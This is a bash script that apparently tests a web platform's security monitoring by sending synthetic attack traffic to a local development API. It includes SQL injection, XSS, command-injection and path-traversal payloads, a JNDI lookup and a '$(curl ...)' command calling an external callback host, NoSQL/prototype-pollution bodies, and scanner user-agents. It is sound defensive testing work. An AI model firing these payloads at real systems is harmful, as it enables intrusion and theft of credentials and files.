#!/usr/bin/env bash
#
# @file attack_security_monitoring.sh
# @path docs/scripts/attack_security_monitoring.sh
# @project JS web-platform
# @author JS
# @created 2026
# @description LOCAL load / test script of the security monitoring (core_security_events).
# Generates real HTTP traffic against YOUR OWN dev API that triggers the detection hooks
# (CaptchaVerificationService, AuthController,
# the throttle exception handler in bootstrap/app.php, the fallback route in api.php,
# CheckPermission middleware, AccountActivationController, PasswordResetController,
# WebSalesLeadController) and, since issue #84 (patches 0388-0390), "who tries what":
# the probe fallback of routes/seo.php (paths outside /api), RequestInspector (scanning tools,
# attack patterns, malformed requests), the enumeration counter (other people's IDs) and the
# samples of requests (payload_sample, secrets hidden, never of a login).
# @dependencies bash, curl; a running dev environment (./dev.sh) - API on 127.0.0.1:8000.
#
# LOCAL DEVELOPMENT / TESTING ONLY - never run it against production or a foreign domain.
# The target is the API (Laravel), NOT the Angular dev server on :4200 - none of the hooks
# runs in the browser, the monitoring watches the backend traffic only.
#
# Usage:
#   chmod +x attack_security_monitoring.sh
#   ./attack_security_monitoring.sh
#
#   # Optional for sections [18] (resource_enumeration) and [19] (permission_denied) - a real
#   # LOW-privilege account WITHOUT 'core-security-view' and WITHOUT forced 2FA (any account
#   # works for [18]; [19] only reports "access passed" for an account with the permission):
#   TEST_USER_EMAIL="low-privilege@example.com" TEST_USER_PASSWORD="Password123!" \
#     ./attack_security_monitoring.sh
#
#   # Only the "who tries what" sections [12]-[19] (skips the old [1]-[11]):
#   ONLY_PROBING=1 ./attack_security_monitoring.sh
#
# Needs: bash + curl (Linux / macOS / WSL / Git Bash).
# Needs a RUNNING Laravel API (./dev.sh) at the address below.

set -uo pipefail

# ── Configuration - adjust to your local environment ─────────────────────
API_BASE="http://127.0.0.1:8000/api"   # APP_URL of the local api/.env
# Root of the same server - paths OUTSIDE /api (/.env, /wp-login.php …). In dev Laravel itself
# answers them (probe fallback of routes/seo.php); in production Caddy forwards them (@probe).
ROOT_BASE="${API_BASE%/api}"
FAKE_EMAIL="utok-test@example.com"      # e-mail used for simulating the brute-force login
SCANNER_UA="Mozilla/5.0 (compatible; SecurityTestBot/1.0)"

# Optional - see section [12] (permission_denied). Empty = the section is skipped.
TEST_USER_EMAIL="${TEST_USER_EMAIL:-}"
TEST_USER_PASSWORD="${TEST_USER_PASSWORD:-}"
# Endpoint the test account must NOT have access to, for section [12] to show something.
TEST_PROTECTED_ENDPOINT="${TEST_PROTECTED_ENDPOINT:-core/security_events}"
# 1 = run only the "who tries what" sections [12]-[19].
ONLY_PROBING="${ONLY_PROBING:-0}"

# Timeouts for EVERY curl call - without them curl waits forever for a TCP connection
# when nothing listens at the address.
CONNECT_TIMEOUT=3   # max seconds to establish the TCP connection
MAX_TIME=8          # max seconds for the whole request (connection + response)

# `-H "Accept: application/json"` - Laravel answers JSON instead of redirects / HTML.
curl_opts=(--connect-timeout "${CONNECT_TIMEOUT}" --max-time "${MAX_TIME}" -s -H "Accept: application/json")

echo "=================================================================="
echo " Security monitoring - LOCAL test traffic"
echo " Target: ${API_BASE}"
echo "=================================================================="
echo

# ── Preflight: check that the API answers at all, BEFORE the attack ───────────
# Uses a public endpoint without authentication (web/public/status).
echo "Checking that the API answers (${API_BASE}/web/public/status)..."
preflight_code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" "${API_BASE}/web/public/status" 2>/dev/null)
preflight_exit=$?

if [ "$preflight_exit" -ne 0 ] || [ "$preflight_code" = "000" ]; then
  echo
  echo "❌ The API does not answer at ${API_BASE} (curl exit code: ${preflight_exit}, HTTP: ${preflight_code})."
  echo
  echo "   Most common causes:"
  echo "   1) The Laravel server is not running - start the dev environment: ./dev.sh"
  echo "      (the API listens on http://127.0.0.1:8000 by default)"
  echo "   2) The server runs on another port / address - change the API_BASE variable at the top"
  echo "      of this script."
  echo "   3) A web server (Apache / nginx) serves the API - check the address / port it really"
  echo "      uses (typically http://localhost/api)."
  echo
  echo "Stopping - an attack against a server that is not running would log nothing anyway."
  exit 1
fi

echo "✅ The API answered (HTTP ${preflight_code}). Starting the test traffic..."
echo

if [ "$ONLY_PROBING" = "1" ]; then
  echo "ONLY_PROBING=1 - skipping sections [1]-[11], running the \"who tries what\" sections [12]-[19]."
  echo
else

# ── [1/19] Brute-force login (login_failed, login_brute_force_suspected,    ──
# ──        login_captcha_failed - see AuthController::CAPTCHA_THRESHOLD)    ──
# NOTE: the RateLimiter key 'login-fail:<email>' lives in the cache (CACHE_STORE=database,
# TTL 15 minutes - AuthController::FAILED_ATTEMPTS_DECAY_SECONDS). Running the script again
# with the same FAKE_EMAIL within 15 minutes requires the captcha FROM THE FIRST attempt
# (the counter remembers the previous run) - correct behaviour, not a bug. To start from
# zero: wait, run `./dev.sh artisan cache:clear`, or change FAKE_EMAIL below.
#
# From the 4th attempt (CAPTCHA_THRESHOLD=3 exceeded) the script sends NO captcha_token,
# so CaptchaVerificationService::verify() gets an empty token and records
# `login_captcha_failed` (reason: empty_token) - this section tests that hook as well.
echo "[1/19] Simulating a brute-force login (10 attempts, e-mail: ${FAKE_EMAIL})..."
for i in $(seq 1 10); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X POST "${API_BASE}/login" \
    -H "Content-Type: application/json" \
    -H "User-Agent: Mozilla/5.0 (SecurityTestScript)" \
    -d "{\"email\":\"${FAKE_EMAIL}\",\"password\":\"spatne-heslo-${i}\"}")
  printf "  pokus %-2s -> HTTP %s\n" "$i" "$code"
done
echo

# ── [2/19] Throttle of /forgot-password (throttle:5,1) + e-mail rate limit ──
# 8 requests for the SAME e-mail also exceed the per-e-mail limiter of
# PasswordResetController (EMAIL_MAX_ATTEMPTS=3/15min) - from the 4th call expect
# `password_reset_email_rate_limited` (limiter of the mailbox, not the IP) besides
# `throttle_exceeded` (IP throttle of the route).
echo "[2/19] Flooding /forgot-password (8 fast requests, the limit is 5/min per IP + 3/15 min per e-mail)..."
for i in $(seq 1 8); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X POST "${API_BASE}/forgot-password" \
    -H "Content-Type: application/json" \
    -d "{\"email\":\"${FAKE_EMAIL}\"}")
  printf "  pokus %-2s -> HTTP %s\n" "$i" "$code"
done
echo

# ── [3/19] Throttle of the public order form (throttle:public-form = 5/min per path + IP) ──
# project-portal/public/sales-orders (PublicFormGuard). A form never keeps a sample of its
# request (personal data) - its events have none.
echo "[3/19] Flooding the public order form (8 fast requests, the limit is 5/min)..."
for i in $(seq 1 8); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X POST "${API_BASE}/project-portal/public/sales-orders" \
    -H "Content-Type: application/json" \
    -d "{\"client_email\":\"spam-cil-${i}@example.com\",\"thema\":\"test\"}")
  printf "  pokus %-2s -> HTTP %s\n" "$i" "$code"
done
echo

# ── [4/19] Scanning / probing - typical paths of automated scanners ─
# Note: these are paths UNDER /api/... (the fallback of routes/api.php). The same paths at the
# root of the server (/.env, /wp-login.php) are section [12] (probe fallback of routes/seo.php,
# issue #84). Every path is a row of the "tried requests" of ONE scan_probe event per IP and
# 5 minutes.
echo "[4/19] Simulating scanning / probing under /api/... (typical paths of vulnerability scanners)..."
SCAN_PATHS=(
  ".env"
  "wp-login.php"
  ".git/config"
  "phpinfo.php"
  "wp-admin"
  "config.php"
  "admin/login"
  "server-status"
  "actuator/health"
  "telescope"
)
for path in "${SCAN_PATHS[@]}"; do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X GET "${API_BASE}/${path}" \
    -H "User-Agent: ${SCANNER_UA}")
  printf "  GET /api/%-20s -> HTTP %s\n" "$path" "$code"
done
echo

# ── [5/19] Invalid refresh token (refresh_token_invalid) ───────────────────
# The refresh token is read only from its HttpOnly cookie (jsw_refresh) - a token in the body
# is ignored (answer "Refresh token is missing.", no event).
echo "[5/19] Sending invalid refresh tokens (5x)..."
for i in $(seq 1 5); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X POST "${API_BASE}/refresh" \
    -H "Accept: application/json" \
    -H "Cookie: jsw_refresh=neplatny-token-${i}-$(date +%s%N)")
  printf "  pokus %-2s -> HTTP %s\n" "$i" "$code"
done
echo

# ── [6/19] Unauthenticated access to a protected route, NO token ──────────
# Caught by the global AuthenticationException handler of bootstrap/app.php
# (unauthenticated_access_attempt, severity info) - `auth:sanctum` middleware tenhle
# refuses the request before it reaches CheckPermission.
echo "[6/19] Calling a protected endpoint (core/users) WITHOUT any token (5x)..."
for i in $(seq 1 5); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X GET "${API_BASE}/core/users")
  printf "  pokus %-2s -> HTTP %s\n" "$i" "$code"
done
echo

# ── [7/19] Unauthenticated access - INVALID / guessed Bearer token ─────────
# Same event_type as [6] (unauthenticated_access_attempt), another path to it - the
# token LOOKS like a valid Sanctum token, it just does not exist in the database. Tests
# the hook with an "almost valid" token, not only with none.
echo "[7/19] Calling a protected endpoint with an INVALID Bearer token (5x)..."
for i in $(seq 1 5); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X GET "${API_BASE}/core/users" \
    -H "Authorization: Bearer 999${i}|neexistujici-sanctum-token-${i}$(date +%s%N)")
  printf "  pokus %-2s -> HTTP %s\n" "$i" "$code"
done
echo

# ── [8/19] Account activation - invalid / unknown token (GET and POST) ─────────
# account_activation_token_invalid (warning) - AccountActivationController::findValidToken().
echo "[8/19] Verifying + activating with a NON-EXISTENT activation token (5x GET, 3x POST)..."
for i in $(seq 1 5); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X GET "${API_BASE}/account-activation/neplatny-aktivacni-token-${i}")
  printf "  GET  pokus %-2s -> HTTP %s\n" "$i" "$code"
done
for i in $(seq 1 3); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X POST "${API_BASE}/account-activation/neplatny-aktivacni-token-post-${i}" \
    -H "Content-Type: application/json" \
    -d '{"password":"Heslo123!","password_confirmation":"Heslo123!"}')
  printf "  POST pokus %-2s -> HTTP %s\n" "$i" "$code"
done
echo

# ── [9/19] Password reset - invalid / unknown token ────────────────────────
# password_reset_token_invalid (warning) - PasswordResetController::resetPassword().
echo "[9/19] Completing a password reset with a NON-EXISTENT token (5x)..."
for i in $(seq 1 5); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X POST "${API_BASE}/reset-password" \
    -H "Content-Type: application/json" \
    -d "{\"token\":\"neplatny-reset-token-${i}\",\"password\":\"Heslo123!\",\"password_confirmation\":\"Heslo123!\"}")
  printf "  pokus %-2s -> HTTP %s\n" "$i" "$code"
done
echo

# ── [10/19] 2FA - invalid / unknown pending-login session ───────────────
# login_2fa_session_invalid (info) - AuthController::verifyTwoFactor()/resendTwoFactor().
# Tests guessing the `login_token` (opaque session identifier), NOT guessing the 6-digit OTP
# code (covered by login_2fa_invalid, not tested here - it would need a real account
# s vynucenou 2FA a platnou pending session).
echo "[10/19] Verifying + requesting a new code with a NON-EXISTENT 2FA session (3x verify, 3x resend)..."
for i in $(seq 1 3); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X POST "${API_BASE}/login/verify-2fa" \
    -H "Content-Type: application/json" \
    -d "{\"login_token\":\"neexistujici-2fa-session-${i}\",\"code\":\"000000\"}")
  printf "  verify pokus %-2s -> HTTP %s\n" "$i" "$code"
done
for i in $(seq 1 3); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X POST "${API_BASE}/login/resend-2fa" \
    -H "Content-Type: application/json" \
    -d "{\"login_token\":\"neexistujici-2fa-session-resend-${i}\"}")
  printf "  resend pokus %-2s -> HTTP %s\n" "$i" "$code"
done
echo

# ── [11/19] Public lead token - unknown ───────────────────────────────
# sales_lead_token_invalid (warning) - SalesLeadController::showByToken() of the project portal.
# The endpoint returns personal data of the contact, so token enumeration is more sensitive
# than on purely informational public endpoints - hence its own event_type, not a silent 404.
echo "[11/19] Loading the order form with a NON-EXISTENT lead token (5x)..."
for i in $(seq 1 5); do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X GET "${API_BASE}/project-portal/public/sales-leads/neexistujici-lead-token-${i}")
  printf "  pokus %-2s -> HTTP %s\n" "$i" "$code"
done
echo

fi  # ONLY_PROBING

# =============================================================================
#  Who tries what (issue #84) - sections [12]-[19]
# =============================================================================
# All requests come from one IP (127.0.0.1 / the Docker gateway): the probing types aggregate
# every path of that IP into one event per 5 minutes - open its detail to see the tried requests.
# The local IP has no network (provider / country) - that needs a public IP and the DB-IP
# database (php artisan security:update-ip-database).

# ── [12/19] Probes OUTSIDE /api (scan_probe + sample of the request) ─────────────
# routes/seo.php answers every other path with a plain 404 and records it. The POST to
# /wp-login.php carries a password: its sample must show pwd=[hidden].
# A sample is taken of the FIRST request of the event window (one scan_probe event per IP and
# 5 minutes) - so the POST goes first. In a full run section [4] starts the window earlier (its
# sample is "GET /api/.env"); to see the POST, run `ONLY_PROBING=1` more than 5 minutes later.
# The probe fallback has throttle:30,1 (together with the /api fallback of section [4]) - more
# requests = 429 + throttle_exceeded, which is correct.
echo "[12/19] Probing paths OUTSIDE /api (bots try them on every server)..."
code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X POST "${ROOT_BASE}/wp-login.php?redirect_to=/wp-admin" \
  -H "User-Agent: ${SCANNER_UA}" -H "Content-Type: application/x-www-form-urlencoded" \
  --data "log=admin&pwd=tajne-heslo-123&rememberme=forever")
printf "  POST /%-50s -> HTTP %s   (sample: pwd=[hidden])\n" "wp-login.php?redirect_to=/wp-admin" "$code"
ROOT_PATHS=(
  ".env"
  ".git/config"
  "wp-login.php"
  "xmlrpc.php"
  "phpmyadmin/index.php"
  "cgi-bin/luci"
  "vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"
  "actuator/env"
  "server-status"
  "HNAP1/"
)
for path in "${ROOT_PATHS[@]}"; do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X GET "${ROOT_BASE}/${path}" -H "User-Agent: ${SCANNER_UA}")
  printf "  GET  /%-50s -> HTTP %s\n" "$path" "$code"
done
echo

# ── [13/19] Scanning tools (tool_signature) ─────────────────────────────────────────
# RequestInspector recognises the User-Agent of known tools; the note of the hit is the tool.
echo "[13/19] Requests with the User-Agent of scanning tools (sqlmap, nikto, nuclei)..."
for ua in "sqlmap/1.8.4#stable (https://sqlmap.org)" "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)" "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))"; do
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X GET "${API_BASE}/web/public/status" -H "User-Agent: ${ua}")
  printf "  %-30s -> HTTP %s\n" "${ua:0:30}" "$code"
done
echo

# ── [14/19] Attack patterns (injection_attempt) ─────────────────────────────────────
# Only the NAMES of the pattern and field are in the event ("sqli: query.id"); the whole value is
# only in the sample of the request (sysadmin). 3+ attempts of one IP in a window = the e-mail
# "Repeated attack attempt" to accounts that switched it on (My account → Preferences) - it
# goes through the queue, so the worker must run; see it in Mailpit (http://127.0.0.1:8025).
echo "[14/19] Sending attack patterns in the query, headers and body..."
send_query() {  # $1 = label, $2 = name of the parameter, $3 = value
  local code
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -G "${API_BASE}/web/public/status" --data-urlencode "$2=$3")
  printf "  %-34s -> HTTP %s\n" "$1" "$code"
}
send_query "SQL injection (query.id)"       id   "1' UNION SELECT email, password FROM users-- -"
send_query "SQL injection time (query.id)"  id   "1 AND SLEEP(5)"
send_query "XSS (query.q)"                  q    '"><script>alert(document.cookie)</script>'
send_query "Template injection (query.name)" name '{{7*7}}'
send_query "Command injection (query.host)" host '127.0.0.1; cat /etc/passwd'
send_query "Path traversal (query.file)"    file '../../../../etc/passwd'
code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X GET "${API_BASE}/web/public/status" \
  -H 'Referer: ${jndi:ldap://x.oastify.com/a}')
printf "  %-34s -> HTTP %s\n" "JNDI + OAST (header.referer)" "$code"
# A body of a probe (no login, no form): the sample keeps it, the password hidden.
code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X POST "${ROOT_BASE}/api.php" \
  -H "Content-Type: application/json" \
  --data '{"user":"admin","password":"tajne","cmd":"$(curl http://x.oastify.com)","tpl":"${7*7}"}')
printf "  %-34s -> HTTP %s   (sample: password [hidden])\n" "Body of a probe (POST /api.php)" "$code"
# Keys of an attack on the login: found by their NAME, but a login is NEVER sampled.
code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X POST "${API_BASE}/login" \
  -H "Content-Type: application/json" \
  --data '{"email":{"$ne":null},"password":{"$ne":null},"__proto__":{"isAdmin":true}}')
printf "  %-34s -> HTTP %s   (no sample - a login)\n" "NoSQL + prototype pollution (login)" "$code"
echo

# ── [15/19] Malformed requests (malformed_request) ──────────────────────────────────
# The XML goes first: the sample of the event is its first request (a login is never sampled).
echo "[15/19] Sending malformed requests (XML, invalid UTF-8, broken JSON)..."
code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X POST "${ROOT_BASE}/xmlrpc.php" \
  -H "Content-Type: text/xml" \
  --data '<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value>admin</value></param><param><value><password>tajne</password></value></param></params></methodCall>')
printf "  %-34s -> HTTP %s   (note: content_type: text/xml)\n" "XML body (POST /xmlrpc.php)" "$code"
code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X GET "${API_BASE}/web/public/status?q=%FF%FE")
printf "  %-34s -> HTTP %s   (note: invalid_utf8)\n" "Invalid UTF-8 (query)" "$code"
code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X POST "${API_BASE}/login" \
  -H "Content-Type: application/json" --data '{"email":"a@b.cz","password":')
printf "  %-34s -> HTTP %s   (note: invalid_json)\n" "Broken JSON (POST /api/login)" "$code"
echo

# ── [16/19] A wrong method with a body (method_not_allowed + sample) ──────────────
# The route exists only as GET: the body is never processed, but its sample is kept (the
# password and the API key hidden).
echo "[16/19] POST with a body to a GET-only endpoint..."
code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X POST "${API_BASE}/web/public/status" \
  -H "Content-Type: application/json" \
  --data '{"debug":true,"admin":{"password":"tajne","api_key":"sk-test-123"},"note":"try POST"}')
printf "  %-34s -> HTTP %s   (expected 405)\n" "POST /api/web/public/status" "$code"
echo

# ── Sign-in of the optional test account (sections [18] and [19]) ─────────────────
test_token=""
if [ -n "$TEST_USER_EMAIL" ] && [ -n "$TEST_USER_PASSWORD" ]; then
  login_response=$(curl "${curl_opts[@]}" \
    -X POST "${API_BASE}/login" \
    -H "Content-Type: application/json" \
    -d "{\"email\":\"${TEST_USER_EMAIL}\",\"password\":\"${TEST_USER_PASSWORD}\"}")
  if echo "$login_response" | grep -q '"requires_2fa"'; then
    echo "⚠️  ${TEST_USER_EMAIL} has forced 2FA - sections [18] and [19] need an account without it."
    echo
  else
    # No jq (no extra dependency) - a rough extraction of "token":"..." from the JSON.
    test_token=$(echo "$login_response" | grep -o '"token":"[^"]*"' | head -n1 | cut -d'"' -f4)
    if [ -z "$test_token" ]; then
      echo "❌ Login of ${TEST_USER_EMAIL} failed - check TEST_USER_EMAIL / TEST_USER_PASSWORD."
      echo "   Server response: ${login_response}"
      echo
    fi
  fi
fi

# ── [17/19] A signed-in account and attack patterns ───────────────────────────────
# The query of a signed-in account is still checked (injection_attempt with its account), its body
# is not (an admin edits pages and templates - code there is content); a request with a token
# is NEVER sampled (it could hold data of a real person).
if [ -n "$test_token" ]; then
  echo "[17/19] Attack pattern in the query of a SIGNED-IN account (event with the account, no sample)..."
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -G "${API_BASE}/web/public/status" \
    -H "Authorization: Bearer ${test_token}" --data-urlencode "id=1' OR '1'='1")
  printf "  %-34s -> HTTP %s\n" "SQL injection with a token" "$code"
else
  echo "[17/19] SKIPPED - needs TEST_USER_EMAIL / TEST_USER_PASSWORD (an account without 2FA)."
fi
echo

# ── [18/19] Trying other people's records (resource_enumeration) ───────────────────
# DELETE of a personal calendar event is allowed to every signed-in account, but only for its OWN
# events - another ID answers 404. From the 10th 404 of one IP + account within 5 minutes it is
# resource_enumeration (with the account → "Everything about this account" shows it).
# The IDs 900000001+ do not exist - nothing is deleted.
if [ -n "$test_token" ]; then
  echo "[18/19] Trying 12 IDs of other people's calendar events (from the 10th = resource_enumeration)..."
  for i in $(seq 1 12); do
    id=$((900000000 + i))
    code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" -X DELETE "${API_BASE}/core/calendar-events/${id}" \
      -H "Authorization: Bearer ${test_token}")
    printf "  DELETE /core/calendar-events/%-10s -> HTTP %s\n" "$id" "$code"
  done
else
  echo "[18/19] SKIPPED - needs TEST_USER_EMAIL / TEST_USER_PASSWORD (an account without 2FA)."
fi
echo

# ── [19/19] OPTIONAL: permission_denied with a real low-privilege account ─
# Unlike [6] / [7] (missing / invalid token) this section tests a VALIDLY
# logged-in user lacking a specific permission - impossible to simulate
# without a real account. Without TEST_USER_EMAIL / TEST_USER_PASSWORD the section
# is skipped (a missing precondition, not an error).
if [ -z "$test_token" ]; then
  echo "[19/19] SKIPPED - permission_denied needs a real test account (TEST_USER_EMAIL /"
  echo "         TEST_USER_PASSWORD) WITHOUT the permission for '${TEST_PROTECTED_ENDPOINT}'."
else
  echo "[19/19] Calling an endpoint without permission (${TEST_PROTECTED_ENDPOINT}) as ${TEST_USER_EMAIL}..."
  code=$(curl "${curl_opts[@]}" -o /dev/null -w "%{http_code}" \
    -X GET "${API_BASE}/${TEST_PROTECTED_ENDPOINT}" \
    -H "Authorization: Bearer ${test_token}")
  printf "  GET /%s -> HTTP %s\n" "$TEST_PROTECTED_ENDPOINT" "$code"
  if [ "$code" = "403" ]; then
    echo "  ✅ Expected result - a 'permission_denied' event should appear."
  elif [ "$code" = "200" ]; then
    echo "  ⚠️  The account HAS the permission for this endpoint - nothing was logged (expected,"
    echo "      not a bug). Set TEST_PROTECTED_ENDPOINT to an endpoint the account must not use."
  fi
fi
echo

echo "=================================================================="
echo " Done. Check admin -> Core -> Security monitoring."
echo "=================================================================="
echo " Expected event types of sections [1]-[11]:"
echo "   login_failed, login_brute_force_suspected, login_captcha_failed,"
echo "   throttle_exceeded, form_captcha_failed, password_reset_email_rate_limited, scan_probe,"
echo "   refresh_token_invalid, unauthenticated_access_attempt,"
echo "   account_activation_token_invalid, password_reset_token_invalid,"
echo "   login_2fa_session_invalid, sales_lead_token_invalid"
echo
echo " Who tries what [12]-[19] (issue #84):"
echo "   scan_probe (paths outside /api), tool_signature, injection_attempt,"
echo "   malformed_request, method_not_allowed, resource_enumeration, permission_denied"
echo "=================================================================="
echo
echo " WHERE TO LOOK (admin -> Core -> Bezpečnostní monitoring):"
echo
echo " • Přehled -> card \"Kdo co zkouší\" (24 h / 7 dní): the IP, its guess (bot / člověk),"
echo "   most tried addresses (/.env, /wp-login.php …), User-Agents (sqlmap, nikto …)."
echo "   \"Zobrazit události průzkumu\" = the list of the probing events only."
echo " • Detail of an event -> \"Zkoušené požadavky\": every tried request (method, address,"
echo "   names of parameters, what was found - e.g. \"sqli: query.id\", how many times)."
echo " • \"Vše o této IP\" / \"Vše o tomto účtu\" in the detail: everything the IP / account"
echo "   did, with a timeline (section [18] has an account -> \"Pravděpodobně člověk\")."
echo " • As SYSADMIN in the detail of scan_probe / injection_attempt / malformed_request /"
echo "   method_not_allowed: \"Zobrazit ukázku požadavku\" -> the request as sent, with"
echo "   pwd / password / api_key shown as [hidden]. A sample is the FIRST request of the event"
echo "   window (one event per IP and 5 minutes): for the wp-login POST of [12] run"
echo "   ONLY_PROBING=1 again after 5 minutes. A login, a form or a request with a token is"
echo "   NEVER sampled (by design) - [3], [14] login, [17]."
echo " • Every view of a sample = a row \"Zobrazena ukázka požadavku…\" in Core -> Logy systému."
echo " • E-mail \"Repeated attack attempt\": switch it on in Můj účet -> Předvolby (an account"
echo "   with the monitoring), run the script again (one e-mail per IP and hour), the queue"
echo "   worker must run; then Mailpit: ${ROOT_BASE%:*}:8025"
echo " • No network (provider / country) for a local IP - that is expected."
echo "=================================================================="
echo
echo " NOT AUTOMATED scenarios (they need a manual change of .env / the database, the script"
echo " deliberately does NOT run them so it changes nothing silently):"
echo
echo " • login_captcha_service_error / captcha 'rejected_by_provider':"
echo "   TURNSTILE_SECRET_KEY in .env is the Cloudflare test key"
echo "   '1x0000...AA', which ALWAYS passes as valid - so this script cannot"
echo "   produce a real captcha rejection. For a manual test, temporarily switch"
echo "   TURNSTILE_SECRET_KEY to '2x0000000000000000000000000000000AA' (the Cloudflare"
echo "   documented 'always fails' key), run 'php artisan config:clear' and try"
echo "   a login with any captcha_token after CAPTCHA_THRESHOLD is exceeded. DO NOT FORGET"
echo "   to restore the key after the test."
echo
echo " • account_activation_blocked_account:"
echo "   needs a real account that (a) has a valid activation token"
echo "   (create a new user in the admin) AND (b) is_blocked=1 (block it"
echo "   right after creating it, BEFORE activation). Then open the activation link of the e-mail -"
echo "   an 'account_activation_blocked_account' event should appear."
echo "=================================================================="